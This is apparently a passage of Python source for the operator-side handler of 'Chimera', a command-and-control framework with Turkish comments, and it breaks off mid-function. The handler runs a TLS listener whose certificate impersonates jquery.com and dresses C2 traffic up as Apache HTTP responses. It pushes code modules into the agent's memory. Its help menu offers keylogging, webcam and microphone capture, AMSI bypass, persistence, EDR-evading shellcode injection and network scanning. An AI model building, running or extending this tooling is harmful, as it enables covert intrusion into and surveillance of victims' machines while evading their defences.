"""
Chimera Multi-Handler Class
Mevcut exploit/multi/handler mimarisine uygun özel handler sınıfı.
Gelecekteki C2 (AES-256-GCM / ECDH) protokolüne hazırlık içerir.
"""

import ast
import atexit
import base64
import contextlib
import os
import socket
import ssl
import struct
import subprocess
import sys
import threading
import time
from datetime import datetime
from pathlib import Path
from typing import Any

try:  # Ok tuşları ve geçmiş için satır düzenleme (Windows'ta yok).
    import readline
except ImportError:  # pragma: no cover - platform bağımlı
    readline = None  # type: ignore[assignment]

from rich import print

from core.cont import CERTS_DIR
from core.handler import BaseHandler
from core.shared_state import shared_state

# Sertifika dosyaları config/certs/ altında tutulur (kök dizin kirletilmez).
CERT_FILE = os.path.join(CERTS_DIR, "server.crt")
KEY_FILE = os.path.join(CERTS_DIR, "server.key")

# openssl subj değeri (kendi kendine imzalı sertifika)
CERT_SUBJECT = "/C=US/ST=California/L=San Francisco/O=jQuery Inc/CN=jquery.com"

# Chimera shell komut geçmişi (ok tuşlarıyla geri çağırma).
HISTORY_FILE = os.path.join(os.path.dirname(CERTS_DIR), "chimera_history")


def _project_root() -> Path:
    """Handler dosyasından proje kök dizinini çözer."""
    for parent in Path(__file__).resolve().parents:
        if (parent / "core").is_dir() and (parent / "modules").is_dir():
            return parent
    return Path.cwd()


def _default_module_dir() -> Path:
    """Operatör tarafındaki standart Chimera modül dizini."""
    return _project_root() / "modules" / "post" / "chimera"


def _module_summary(source: str) -> str:
    """Modül kaynağının ilk docstring satırını döndürür."""
    try:
        doc = ast.get_docstring(ast.parse(source)) or ""
    except SyntaxError:
        return ""
    return doc.strip().splitlines()[0] if doc.strip() else ""


def _top_level_imports(tree: ast.Module) -> set[str]:
    """Modülün üst seviye import ettiği kök paket adlarını toplar."""
    names: set[str] = set()
    for node in tree.body:
        if isinstance(node, ast.Import):
            for alias in node.names:
                names.add(alias.name.split(".")[0])
        elif isinstance(node, ast.ImportFrom) and node.level == 0 and node.module:
            names.add(node.module.split(".")[0])
    return names


def _defines_agent_code(tree: ast.Module) -> bool:
    """Modül, hedefe gönderilen AGENT_CODE kaynağını gömüyor mu?"""
    for node in tree.body:
        if isinstance(node, ast.Assign):
            targets = node.targets
        elif isinstance(node, ast.AnnAssign):
            targets = [node.target]
        else:
            continue
        if any(isinstance(t, ast.Name) and t.id == "AGENT_CODE" for t in targets):
            return True
    return False


def analyze_local_module(path: Path | str) -> dict[str, Any]:
    """
    Bir .py dosyasının ajana doğrudan yüklenebilir olup olmadığını analiz eder.

    Returns:
        dict: `name`, `path`, `summary`, `imports`, `non_stdlib`, `bridge`,
        `error` alanları.
    """
    module_path = Path(path)
    info: dict[str, Any] = {
        "name": module_path.stem,
        "path": str(module_path),
        "summary": "",
        "imports": [],
        "non_stdlib": [],
        "bridge": False,
        "error": "",
    }

    try:
        source = module_path.read_text(encoding="utf-8", errors="ignore")
    except OSError as exc:
        info["error"] = str(exc)
        return info

    info["summary"] = _module_summary(source)

    try:
        tree = ast.parse(source)
    except SyntaxError as exc:
        info["error"] = f"sözdizimi hatası: {exc.msg} ({exc.lineno}. satır)"
        return info

    stdlib = getattr(sys, "stdlib_module_names", frozenset())
    info["imports"] = sorted(_top_level_imports(tree))
    info["non_stdlib"] = sorted(
        name for name in info["imports"] if name not in stdlib
    )
    info["bridge"] = _defines_agent_code(tree)

    if info["bridge"]:
        # Framework post modülünün dosyası operatörde çalışır; ajana yalnızca
        # gömülü AGENT_CODE gider. Bu yüzden import kontrolü ona yapılır.
        agent_code = _extract_agent_code(module_path) or ""
        info["agent_code_bytes"] = len(agent_code.encode("utf-8"))
        try:
            agent_tree = ast.parse(agent_code)
        except SyntaxError as exc:
            info["agent_error"] = f"sözdizimi hatası: {exc.msg}"
        else:
            agent_imports = sorted(_top_level_imports(agent_tree))
            info["agent_imports"] = agent_imports
            info["agent_non_stdlib"] = [
                name for name in agent_imports if name not in stdlib
            ]

    return info


def discover_local_modules(base_dir: Path | str | None = None) -> list[dict[str, Any]]:
    """
    Yerel olarak yüklenebilecek Chimera modüllerini analiz ederek listeler.

    Args:
        base_dir (Path | str | None): Taranacak dizin. Verilmezse
            `modules/post/chimera/` kullanılır.

    Returns:
        list[dict[str, Any]]: `analyze_local_module()` kayıtları.
    """
    base = Path(base_dir) if base_dir else _default_module_dir()
    if not base.is_dir():
        return []

    modules: list[dict[str, Any]] = []
    for path in sorted(base.glob("*.py")):
        if path.name.startswith("_"):
            continue
        modules.append(analyze_local_module(path))
    return modules


def _extract_agent_code(path: Path | str) -> str | None:
    """Framework post modülündeki gömülü AGENT_CODE kaynağını çıkarır."""
    try:
        source = Path(path).read_text(encoding="utf-8", errors="ignore")
        tree = ast.parse(source)
    except (OSError, SyntaxError):
        return None

    for node in tree.body:
        if isinstance(node, ast.Assign):
            is_agent_code = any(
                isinstance(t, ast.Name) and t.id == "AGENT_CODE" for t in node.targets
            )
            value = node.value
        elif isinstance(node, ast.AnnAssign):
            is_agent_code = (
                isinstance(node.target, ast.Name) and node.target.id == "AGENT_CODE"
            )
            value = node.value
        else:
            continue

        if is_agent_code and isinstance(value, ast.Constant) and isinstance(value.value, str):
            return value.value
    return None


def _resolve_local_module_target(target: str) -> Path | None:
    """Modül adını veya dosya yolunu yerel bir dosya/dizin yoluna çözer."""
    cleaned = target.strip(" ,\"'")
    if not cleaned:
        return None

    candidate = Path(cleaned)
    if candidate.exists():
        return candidate

    if "/" not in cleaned and "\\" not in cleaned:
        filename = cleaned if cleaned.endswith(".py") else f"{cleaned}.py"
        in_default = _default_module_dir() / filename
        if in_default.exists():
            return in_default

    return None


def _normalize_module_name(raw: str) -> str:
    """Yol, .py uzantısı veya sondaki noktalama işaretlerinden modül adını ayırır."""
    cleaned = raw.strip(" ,\"'")
    if not cleaned:
        return ""
    if cleaned.endswith(".py") or "/" in cleaned or "\\" in cleaned:
        return Path(cleaned).stem
    return cleaned


def module_load_blocker(info: dict[str, Any], force: bool = False) -> str | None:
    """
    Modülün ajana gönderilmesini engelleyen nedeni döndürür.

    Args:
        info (dict): `analyze_local_module()` çıktısı.
        force (bool): True ise stdlib dışı import uyarısı engel olmaz.

    Returns:
        str | None: Engel varsa açıklama, yoksa None.
    """
    if info.get("error"):
        return f"[!] Modül analiz edilemedi: {info['error']}"

    if info.get("bridge"):
        name = info["name"]
        if info.get("agent_error"):
            return (
                f"[!] '{name}' gömülü AGENT_CODE ayrıştırılamadı: {info['agent_error']}\n"
                "    Modül dosyasını düzeltin."
            )
        agent_non_stdlib = info.get("agent_non_stdlib") or []
        if not info.get("agent_code_bytes"):
            return (
                f"[!] '{name}' içinde gönderilebilir AGENT_CODE bulunamadı.\n"
                "    Bu modülü framework üzerinden çalıştırın: "
                f"use post/chimera/{name} → set SESSION <id> → run"
            )
        if agent_non_stdlib and not force:
            names = ", ".join(agent_non_stdlib)
            return (
                f"[!] '{name}' gömülü AGENT_CODE hedefte bulunmayan kütüphaneler "
                f"içe aktarıyor: {names}\n"
                "    Hedefte yalnızca Python standart kütüphanesi varsayılır; "
                "pip ile kurulum yapılmaz."
            )
        # Köprü modülü: dosya değil, yalnızca AGENT_CODE gönderilir.
        return None

    if info.get("non_stdlib") and not force:
        names = ", ".join(info["non_stdlib"])
        return (
            f"[!] '{info['name']}' hedefte bulunmayan kütüphaneler içe aktarıyor: {names}\n"
            "    Hedefte yalnızca Python standart kütüphanesi varsayılır; pip ile kurulum yapılmaz.\n"
            "    Yine de göndermek için: loadmodule --force <ad_veya_yol>"
        )

    return None


def _display_path(path: Path | str) -> str:
    """Yolu proje köküne göre kısaltır; dışındaysa mutlak yolu döndürür."""
    candidate = Path(path)
    try:
        return str(candidate.resolve().relative_to(_project_root()))
    except ValueError:
        return str(candidate)


def format_local_modules(
    modules: list[dict[str, Any]], base_dir: Path | str | None = None
) -> str:
    """Modül listesini yükleme türüne göre gruplayıp metne çevirir."""
    base = Path(base_dir) if base_dir else _default_module_dir()
    if not modules:
        return (
            f"[!] Yüklenebilir modül bulunamadı: {base}\n"
            "    loadmodule <dosya.py> ile istediğiniz yolu verebilirsiniz."
        )

    loadable = [
        m
        for m in modules
        if not m.get("bridge") and not m.get("non_stdlib") and not m.get("error")
    ]
    bridges = [m for m in modules if m.get("bridge")]

    loadable_ids = {id(m) for m in loadable}
    bridge_ids = {id(m) for m in bridges}
    others = [m for m in modules if id(m) not in loadable_ids | bridge_ids]

    width = max(len(m["name"]) for m in modules)
    lines: list[str] = []

    def add_group(title: str, items: list[dict[str, Any]], note: str = "") -> None:
        if not items:
            return
        lines.append(f"[*] {title}:")
        for item in items:
            summary = f" — {item['summary']}" if item.get("summary") else ""
            detail = ""
            non_stdlib = item.get("non_stdlib") or []
            if non_stdlib and not item.get("bridge"):
                detail = f" (hedefte yok: {', '.join(non_stdlib)})"
            if item.get("error"):
                detail = f" ({item['error']})"
            lines.append(
                f"  {item['name']:<{width}}  {_display_path(item['path'])}"
                f"{summary}{detail}"
            )
        if note:
            lines.append(f"  → {note}")
        lines.append("")

    add_group(
        "Doğrudan yüklenebilir agent modülleri",
        loadable,
        "loadmodule <ad_veya_yol>",
    )
    add_group(
        "Framework post modülleri (yalnızca AGENT_CODE gönderilir)",
        bridges,
        "loadmodule <ad_veya_yol>  →  runmodule <ad> [fonksiyon]",
    )
    add_group(
        "Diğer dosyalar (hedefte eksik kütüphane olabilir)",
        others,
        "loadmodule --force <ad_veya_yol>",
    )

    lines.append(
        "Komutlar: modules | loadmodule <ad_veya_yol> | runmodule <ad> [fonksiyon] | listmodules"
    )
    lines.append("Örnek   : loadmodule enum_system  →  runmodule enum_system run")
    return "\n".join(lines)


class Handler(BaseHandler):
    """
    Chimera Agent için özel handler sınıfı.
    """

    def __init__(self, options: dict[str, Any]):
        super().__init__(options)
        self.session_id = None
        self.cert_file = os.path.abspath(options.get("CERT_FILE", CERT_FILE))
        self.key_file = os.path.abspath(options.get("KEY_FILE", KEY_FILE))
        self.cert_ready = self.check_and_generate_cert()

    def check_and_generate_cert(self) -> bool:
        """
        SSL sertifikası yoksa üretir, üretilemezse False döner.

        Sertifika `config/certs/` altında tutulur; özel anahtar 0600 izinle
        yazılır. openssl argüman listesi ile çağrılır (shell=True kullanılmaz).

        Returns:
            bool: Sertifika mevcut ve kullanılabilir ise True.
        """
        if os.path.exists(self.cert_file) and os.path.exists(self.key_file):
            return True

        print(f"[*] SSL Sertifikası oluşturuluyor... ({self.cert_file})")
        try:
            os.makedirs(os.path.dirname(self.cert_file), exist_ok=True)
            os.makedirs(os.path.dirname(self.key_file), exist_ok=True)

            subprocess.check_call(
                [
                    "openssl",
                    "req",
                    "-new",
                    "-newkey",
                    "rsa:2048",
                    "-days",
                    "365",
                    "-nodes",
                    "-x509",
                    "-keyout",
                    self.key_file,
                    "-out",
                    self.cert_file,
                    "-subj",
                    CERT_SUBJECT,
                ],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
            )

            # Özel anahtar yalnızca sahibi tarafından okunabilsin
            with contextlib.suppress(OSError):
                os.chmod(self.key_file, 0o600)

            print("[+] Sertifika oluşturuldu.")
            return True

        except FileNotFoundError:
            print("[!] 'openssl' bulunamadı — SSL dinleyici başlatılamaz.")
            print("[*] macOS: brew install openssl | Linux: apt install openssl")
            return False
        except Exception as e:
            print(f"[!] Sertifika oluşturma hatası: {e}")
            print("[!] Lütfen openssl'in yüklü olduğundan emin olun.")
            return False

    def start(self):
        """
        Soketi oluşturur, bağlar ve dinlemeye başlar.
        Bağlantılar ayrı thread'de işlenir; accept kısa timeout ile
        stop()/CTRL+C'ye yanıt verir.
        """
        # Sertifika yoksa dinleyici hiç açılmaz (belirsiz SSL hatası yerine net mesaj)
        if not getattr(self, "cert_ready", False):
            print("[!] SSL sertifikası hazır değil — Chimera handler başlatılamıyor.")
            return False

        try:
            self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.sock.bind((self.lhost, self.lport))
            self.sock.listen(5)

            self.running = True
            poll_timeout = self.accept_timeout if self.accept_timeout > 0 else 0.5
            self.sock.settimeout(poll_timeout)
            print(f"[*] Dinleniyor: {self.lhost}:{self.lport}")
            print("[*] Durdurmak: jobs -k   |  ön planda beklemede: CTRL+C")

            while self.running:
                try:
                    client_sock, client_addr = self.sock.accept()
                    print(f"[+] Bağlantı geldi: {client_addr[0]}:{client_addr[1]}")

                    with self.clients_lock:
                        if len(self.clients) >= self.max_clients:
                            print(
                                f"[!] Maksimum istemci ({self.max_clients}); bağlantı reddedildi."
                            )
                            with contextlib.suppress(BaseException):
                                client_sock.close()
                            continue

                    self.client_sock = client_sock
                    self.client_addr = client_addr

                    session_id = None
                    if shared_state.session_manager:
                        connection_info = {
                            "host": client_addr[0],
                            "port": client_addr[1],
                            "type": "Chimera",
                        }
                        session_id = shared_state.session_manager.add_session(
                            self, connection_info
                        )
                        print(f"[*] Oturum açıldı: Session {session_id}")

                    client_thread = threading.Thread(
                        target=self._handle_client_thread,
                        args=(client_sock, client_addr, session_id),
                        daemon=True,
                    )
                    client_key = (
                        session_id if session_id is not None else id(client_sock)
                    )
                    with self.clients_lock:
                        self.clients[client_key] = {
                            "sock": client_sock,
                            "addr": client_addr,
                            "thread": client_thread,
                        }
                    client_thread.start()

                except TimeoutError:
                    continue
                except OSError:
                    if not self.running:
                        break
                    continue
                except KeyboardInterrupt:
                    raise
                except Exception as e:
                    if self.running:
                        print(f"[!] Bağlantı kabul hatası: {e}")

        except KeyboardInterrupt:
            print("\n[*] Dinleyici durduruluyor...")
        except Exception as e:
            print(f"[!] Hata: {e}")
        finally:
            self.stop()

    def handle_connection(
        self, client_sock: socket.socket, session_id: int | None = None
    ):
        """
        Yeni gelen bağlantıyı karşılar ve yönetir.
        """
        self.client_sock = client_sock
        self.session_id = session_id

        print(
            f"[*] Chimera Handler: Yeni bağlantı kabul edildi. (Session: {session_id})"
        )

        # 1. SSL/TLS Handshake (C2 Encryption)
        try:
            context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
            context.load_cert_chain(certfile=self.cert_file, keyfile=self.key_file)

            # AES-256-GCM / ECDH kullanımını teşvik et
            # Modern SSL varsayılanları genellikle bunu yapar ama biz yine de belirtelim
            try:
                context.set_ciphers(
                    "ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384"
                )
            except Exception:
                pass  # Sistem desteklemiyorsa varsayılanları kullan

            self.client_sock = context.wrap_socket(client_sock, server_side=True)
            cipher = self.client_sock.cipher()
            print(
                f"[*] Şifreli Bağlantı Kuruldu: {cipher[0]} ({cipher[1]} bit) - {cipher[2]}"
            )

        except Exception as e:
            print(f"[!] SSL Handshake Hatası: {e}")
            return

        # 2. Ajan Kimlik Doğrulaması / Sistem Bilgisi Alma

        # 2. Ajan Kimlik Doğrulaması / Sistem Bilgisi Alma
        try:
            # İlk mesajın sysinfo olmasını bekliyoruz
            sysinfo = self.recv_data()
            if sysinfo:
                print(f"[+] Ajan Bilgisi: {sysinfo}")

                # Session manager'daki bilgiyi güncelle (Opsiyonel)
                if shared_state.session_manager and self.session_id:
                    session = shared_state.session_manager.get_session(self.session_id)
                    if session:
                        # Extra info olarak ekle
                        session["info"]["extra"] = sysinfo
                        # Session tipini güncelle
                        session["type"] = "Chimera"

        except Exception as e:
            print(f"[!] Handshake hatası: {e}")
            return

        # 3. Arka plan / Ön plan etkileşimi
        # MultiHandler her zaman thread açar ve (gerekirse) main thread'den 'interact' çağrısı yapar.
        # Biz burada sadece soket bağlantısını tutmakla yükümlüyüz.
        background = str(self.options.get("BACKGROUND", "false")).lower() in [
            "true",
            "1",
            "yes",
            "y",
        ]

        if background:
            if self.session_id and shared_state.session_manager:
                session = shared_state.session_manager.get_session(self.session_id)
                # Session içindeki sysinfo'dan PID'yi parse etmeye çalışabiliriz, veya ekrana sadece Thread/Session ID basabiliriz
                print(
                    f"[*] Chimera Session {self.session_id} arka planda açıldı. (PID: {threading.get_ident()})"
                )
            else:
                print(
                    f"[*] Chimera Session {self.session_id} arka planda açıldı. (PID: {threading.get_ident()})"
                )
            print(f"[*] Etkileşim için 'sessions -i {self.session_id}' kullanın.\n")

        # Peer ölünce dön — aksi halde ölü session listede kalır
        self.keep_connection_alive(self.client_sock)

    def interact(self, session_id: int):
        """
        Oturumla etkileşime geçen (Interactive Shell) metod.
        'sessions -i ID' komutuyla çağrılır.
        """
        self.interactive_session()

    def _loot_save_path(self, filename: str, category: str = "downloads") -> str:
        """Aktif workspace loot'una kaydet; yoksa CWD (geriye uyumlu)."""
        try:
            from core.workspace_manager import get_workspace_manager

            wm = get_workspace_manager()
            if wm and wm.active_name:
                return str(wm.resolve_save_path(filename, category=category))
        except Exception:
            pass
        if category in ("screenshots", "media", "logs"):
            d = os.path.join(os.getcwd(), category)
            os.makedirs(d, exist_ok=True)
            return os.path.join(d, filename)
        return os.path.join(os.getcwd(), filename)

    def send_data(self, data: str):
        """HTTP Response olarak şifreli veri gönderir."""
        if not self.client_sock:
            return
        try:
            encoded_body = data.encode("utf-8")

            # HTTP Response Oluştur (Obfuscation)
            http_response = (
                b"HTTP/1.1 200 OK\r\n"
                b"Server: Apache/2.4.41 (Ubuntu)\r\n"
                b"Date: "
                + time.strftime("%a, %d %b %Y %H:%M:%S GMT", time.gmtime()).encode()
                + b"\r\n"
                b"Content-Type: application/javascript; charset=utf-8\r\n"
                b"Content-Length: " + str(len(encoded_body)).encode() + b"\r\n"
                b"Connection: keep-alive\r\n"
                b"\r\n"
            )

            self.client_sock.sendall(http_response + encoded_body)
        except Exception as e:
            print(f"[!] Veri gönderme hatası: {e}")

    def recv_data(self) -> str:
        """HTTP Request içinden veriyi okur."""
        if not self.client_sock:
            return ""
        try:
            # Headerları oku (\r\n\r\n bulana kadar)
            header_buffer = b""
            while b"\r\n\r\n" not in header_buffer:
                chunk = self.client_sock.recv(1)
                if not chunk:
                    return ""
                header_buffer += chunk

            # Content-Length bul
            headers = header_buffer.decode("utf-8", errors="ignore")
            content_length = 0
            for line in headers.split("\r\n"):
                if line.lower().startswith("content-length:"):
                    with contextlib.suppress(BaseException):
                        content_length = int(line.split(":")[1].strip())

            # Body'yi oku
            body = b""
            while len(body) < content_length:
                chunk = self.client_sock.recv(content_length - len(body))
                if not chunk:
                    break
                body += chunk

            return body.decode("utf-8")
        except Exception as e:
            print(f"[!] Veri alma hatası: {e}")
            return ""

    def start_shell_mode(self, tunnel_port: int):
        """Ayrı TCP tüneli üzerinden shell etkileşimini yönetir.

        Agent tarafında açılan shell tüneline bağlanır, raw I/O yapar.
        Shell kapanınca sadece tünel soketi kapatılır; C2 bağlantısı korunur.

        Args:
            tunnel_port: Agent'ın açtığı shell tüneli port numarası.
        """
        print("-" * 50)
        print("[*] Raw Shell Moduna geçildi (Ayrı Tünel).")
        print("[*] Çıkış için 'exit' yazıp Enter'layın.")
        print("-" * 50)

        # ── 1. Agent'ın shell tüneline bağlan ──────────────────────
        # Agent'ın IP adresi = mevcut C2 bağlantısındaki peer
        try:
            agent_host = self.client_sock.getpeername()[0]
        except Exception:
            agent_host = self.lhost  # Fallback

        try:
            shell_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            shell_sock.settimeout(15)
            shell_sock.connect((agent_host, tunnel_port))
            shell_sock.settimeout(None)
            print(f"[*] Shell tüneline bağlanıldı: {agent_host}:{tunnel_port}")
        except Exception as e:
            print(f"[!] Shell tüneline bağlanılamadı: {e}")
            return

        # ── 2. Raw I/O: shell_sock ↔ kullanıcı terminal ───────────
        stop_event = threading.Event()

        def recv_loop():
            """Shell Socket -> STDOUT"""
            while not stop_event.is_set():
                try:
                    if not shell_sock:
                        break
                    data = shell_sock.recv(4096)
                    if not data:
                        stop_event.set()
                        break
                    print(data.decode("utf-8", errors="replace"), end="", flush=True)
                except Exception:
                    stop_event.set()
                    break

        t = threading.Thread(target=recv_loop, daemon=True)
        t.start()

        try:
            while not stop_event.is_set():
                try:
                    cmd = sys.stdin.readline()
                except EOFError:
                    break

                if not cmd:
                    break

                if cmd.strip() == "exit":
                    with contextlib.suppress(BaseException):
                        shell_sock.send(b"exit_shell_mode_now")
                    stop_event.set()
                    break

                try:
                    shell_sock.send(cmd.encode("utf-8"))
                except:
                    stop_event.set()
                    break

        except KeyboardInterrupt:
            with contextlib.suppress(BaseException):
                shell_sock.send(b"exit_shell_mode_now")
            stop_event.set()

        # ── 3. Temizlik — sadece shell soketini kapat ─────────────
        print("\n[*] Shell modundan çıkıldı.")
        with contextlib.suppress(BaseException):
            shell_sock.close()

        # C2 bağlantısı (self.client_sock) DOKUNULMAZ
        # Session silinmez — chimera prompt'a doğrudan dönülür

    _history_hook_registered = False

    def _enable_line_editing(self) -> None:
        """Ok tuşları, geçmiş ve dosya tamamlama için readline'ı hazırlar."""
        if readline is None or not sys.stdin.isatty():
            return

        history_path = Path(HISTORY_FILE)
        with contextlib.suppress(OSError):
            history_path.parent.mkdir(parents=True, exist_ok=True)
            readline.read_history_file(history_path)

        readline.set_history_length(1000)
        # Tab ile dosya yolu tamamlama (macOS libedit ve GNU readline uyumlu).
        doc = readline.__doc__ or ""
        if "libedit" in doc:
            readline.parse_and_bind("bind ^I rl_complete")
        else:
            readline.parse_and_bind("tab: complete")

        if not Handler._history_hook_registered:
            atexit.register(self._save_history)
            Handler._history_hook_registered = True

    @staticmethod
    def _save_history() -> None:
        """Komut geçmişini diske yazar."""
        if readline is None:
            return
        with contextlib.suppress(OSError):
            readline.write_history_file(HISTORY_FILE)

    def interactive_session(self):
        """Basit interaktif komut satırı."""
        print("-" * 50)
        print(
            f"[*] Chimera Session {self.session_id} aktif. Çıkmak için 'background' veya 'bg'."
        )
        print("[*] Modül listesi: 'modules' | Tüm komutlar: 'help'")
        print("-" * 50)

        self._enable_line_editing()

        while True:
            try:
                cmd = input(f"chimera ({self.session_id}) > ")
                if not cmd.strip():
                    continue

                # Kullanıcı yanlışlıkla kopyala-yapıştır yaparken "chimera (1) > " kısmını da alırsa temizle
                import re

                cmd = re.sub(r"^chimera\s*\(\d+\)\s*>\s*", "", cmd.strip())
                if not cmd:
                    continue

                cmd_lower = cmd.lower()

                # Kullanıcının sık yazdığı "load ..." önekini hedef shell'e göndermeden yakala.
                if cmd_lower.startswith("load "):
                    remainder = cmd.split(None, 1)[1].strip()
                    if remainder == "modules" or remainder.lower().startswith("list "):
                        print(format_local_modules(discover_local_modules()))
                        continue
                    if remainder.lower().startswith("module "):
                        remainder = remainder.split(None, 1)[1].strip()
                    if remainder and _resolve_local_module_target(remainder) is not None:
                        print(
                            f"[!] 'load' Chimera komutu değil; doğrusu: loadmodule {remainder}"
                        )
                        continue

                if cmd_lower in ["exit", "quit"]:
                    # Session'ı kapat
                    print("[*] Bağlantı kapatılıyor...")
                    self.send_data("terminate")
                    if shared_state.session_manager and self.session_id:
                        with shared_state.session_manager.lock:
                            if self.session_id in shared_state.session_manager.sessions:
                                del shared_state.session_manager.sessions[
                                    self.session_id
                                ]
                    self.session_id = None
                    break

                if cmd_lower in ["background", "bg"]:
                    # Arka plana at (Session açık kalır)
                    print(f"[*] Session {self.session_id} arka plana atıldı.")
                    break

                # Yardım komutu
                if cmd_lower in ["help", "?"]:
                    help_text = """
╔════════════════════════════════════════════════════════════════╗
║              CHIMERA AGENT - KULLANILABILIR KOMUTLAR           ║
╚════════════════════════════════════════════════════════════════╝

[Oturum Yönetimi]
  background, bg        - Oturumu arka plana at
  exit, quit            - Ajanı sonlandır ve bağlantıyı kes

[Sistem Bilgisi]
  sysinfo               - Detaylı sistem bilgisi (OS, IP, process, yetki)
  detect                - Ortam analizi (AV/EDR ve VM/Sandbox tespiti)
  pwd                   - Mevcut dizini göster

[Dosya İşlemleri]
  ls [path]             - Dizin içeriğini listele
  cd <path>             - Dizin değiştir
  mkdir <path>          - Klasör oluştur
  rm <path>             - Dosya/klasör sil
  upload <local> [remote] - Dosya yükle
  download <remote>     - Dosya indir

[Gözetleme]
  screenshot [q] [fmt]  - Ekran görüntüsü al (Örn: screenshot 80 jpeg)
  webcam_snap           - Web kamerasından anlık görüntü al
  audio_record [sn]     - Mikrofondan ses kaydı al (Örn: audio_record 10)
  keylogger_start       - Keylogger başlat (Windows)
  keylogger_stop        - Keylogger durdur
  keylogger_dump        - Tuş kayıtlarını getir ve kaydet
  clipboard_get         - Pano içeriğini oku
  clipboard_set <text>  - Pano içeriğini değiştir

[Komut Çalıştırma]
  shell                 - İnteraktif shell başlat
  <komut>               - Sistem komutu çalıştır (örn: whoami, ipconfig)

[Modül Yönetimi]
  modules                 - Yerel modülleri tipe göre listele
  loadmodule [--force] <ad|yol> - Modülü hafızaya yükle (boşsa liste)
  runmodule <ad> [fonk]   - Yüklü modülü çalıştır (fonk yoksa 'run')
  listmodules             - Hedefte yüklü modülleri ve fonksiyonlarını listele

  İki modül türü:
    1) Doğrudan ajan modülü: tek .py, yalnızca stdlib → loadmodule <yol>
    2) Framework post modülü: dosya core.* import eder; loadmodule yalnızca
       gömülü AGENT_CODE'u gönderir → loadmodule <ad> → runmodule <ad> run
       (framework konsolunda: use post/chimera/<ad> → set SESSION <id> → run)
  Hedefe kütüphane kurulmaz; üçüncü parti import engellenir.
  Bilinçli bypass: loadmodule --force <yol>

[Evasion & Persistence]
  amsi_bypass           - Windows AMSI korumasını bellekte patchle (Bypass)
  persistence_install   - Ajanı sistem başlangıcına ekle (Kalıcılık)
  persistence_remove    - Kalıcılık ayarlarını temizle

[Process Injection / Migration]
  inject_list                         - Enjeksiyona uygun process'leri listele
  inject_shellcode <PID> <file>       - Shellcode dosyasını hedef PID'e enjekte et
  inject_shellcode_nt <PID> <file>    - NtCreateThreadEx ile enjeksiyon (EDR atlatma)
  inject_migrate <PID> [file]         - Hedef process'e migrate et (opsiyonel shellcode)

[Port Forwarding (Tünelleme)]
  portfwd add <port> <host> <port>    - Yeni port forwarding tüneli başlat
  portfwd list                        - Aktif tünelleri listele
  portfwd del <id>                    - Tüneli kaldır
  portfwd stop                        - Tüm tünelleri durdur

[Network Scanner (Ağ Tarama)]
  netscan sweep <CIDR> [timeout]      - Ping sweep (host keşfi)
  netscan arp [CIDR]                  - ARP tablosu taraması (Layer 2)
  netscan ports <HOST> [aralık]       - TCP port taraması (ör: 1-1024, 22,80,443)

═══════════════════════════════════════════════════════════════════
"""
                    print(help_text)
                    continue

                # Yüklenebilir yerel modülleri listele
                if cmd_lower in ("modules", "loadmodule", "loadmodule list"):
                    print(format_local_modules(discover_local_modules()))
                    continue

                # Modül Yükleme: Yerel Python dosyasını (veya adını) uzak ajanın belleğine yükle
                if cmd_lower.startswith("loadmodule "):
                    try:
                        raw_args = cmd.split(" ", 1)[1].strip()
                        tokens = raw_args.split()
                        force_load = "--force" in tokens
                        target_tokens = [t for t in tokens if t != "--force"]
                        target_arg = " ".join(target_tokens).strip()
                        if not target_arg:
                            print("[!] Kullanım: loadmodule [--force] <modül_adı_veya_yol>")
                            continue

                        resolved = _resolve_local_module_target(target_arg)
                        if resolved is None:
                            print(
                                f"[!] Modül veya dosya bulunamadı: {target_arg}\n"
                                "    Kullanılabilir modüller için: modules"
                            )
                            continue

                        if resolved.is_dir():
                            print(
                                format_local_modules(
                                    discover_local_modules(resolved), resolved
                                )
                            )
                            continue

                        info = analyze_local_module(resolved)
                        blocker = module_load_blocker(info, force=force_load)
                        if blocker:
                            print(blocker)
                            continue

                        # Köprü modülünün dosyası operatör tarafındadır; ajana
                        # yalnızca gömülü stdlib AGENT_CODE gönderilir (zorla bile).
                        if info.get("bridge"):
                            agent_code = _extract_agent_code(resolved)
                            if not agent_code:
                                print(
                                    f"[!] '{info['name']}' içinde gönderilebilir AGENT_CODE yok.\n"
                                    "    Framework üzerinden çalıştırın: "
                                    f"use post/chimera/{info['name']} → set SESSION <id> → run"
                                )
                                continue
                            payload_bytes = agent_code.encode("utf-8")
                            print(
                                f"[*] '{info['name']}' framework köprüsü; yalnızca stdlib "
                                f"AGENT_CODE gönderiliyor ({len(payload_bytes)} bytes)."
                            )
                        else:
                            payload_bytes = resolved.read_bytes()

                        b64_content = base64.b64encode(payload_bytes).decode("utf-8")
                        module_name = resolved.stem

                        # Yeni komutu hazırla
                        print(
                            f"[*] Modül gönderiliyor: {module_name} ({len(payload_bytes)} bytes)"
                        )
                        cmd = f"loadmodule {module_name} {b64_content}"

                    except Exception as e:
                        print(f"[!] Modül hazırlama hatası: {e!s}")
                        continue

                # Modül Çalıştırma: kullanım yardımı ve ad normalizasyonu
                if cmd_lower == "runmodule":
                    print(
                        "[!] Kullanım: runmodule <modül_adı> [fonksiyon]\n"
                        "    Örnek   : runmodule enum_system run\n"
                        "    Modül adı dosya adıdır (uzantısız): enum_system.py → enum_system\n"
                        "    Yüklü modüller: listmodules | Yerel modüller: modules"
                    )
                    continue

                if cmd_lower.startswith("runmodule "):
                    run_parts = cmd.split()
                    if len(run_parts) >= 2:
                        norm_name = _normalize_module_name(run_parts[1])
                        if not norm_name:
                            print("[!] Kullanım: runmodule <modül_adı> [fonksiyon]")
                            continue
                        run_parts[0] = "runmodule"
                        run_parts[1] = norm_name
                        if len(run_parts) >= 3:
                            run_parts[2] = run_parts[2].strip(" ,\"'")
                        cmd = " ".join(run_parts)

                # Process Injection: Shellcode dosyasını oku ve enjekte et
                # Kullanım: inject_shellcode <PID> <local_shellcode_file>
                if cmd_lower.startswith("inject_shellcode ") or cmd_lower.startswith(
                    "inject_shellcode_nt "
                ):
                    try:
                        use_nt = cmd_lower.startswith("inject_shellcode_nt ")
                        prefix = (
                            "inject_shellcode_nt " if use_nt else "inject_shellcode "
                        )
                        rest = cmd[len(prefix) :].strip().split(None, 1)

                        if len(rest) < 2:
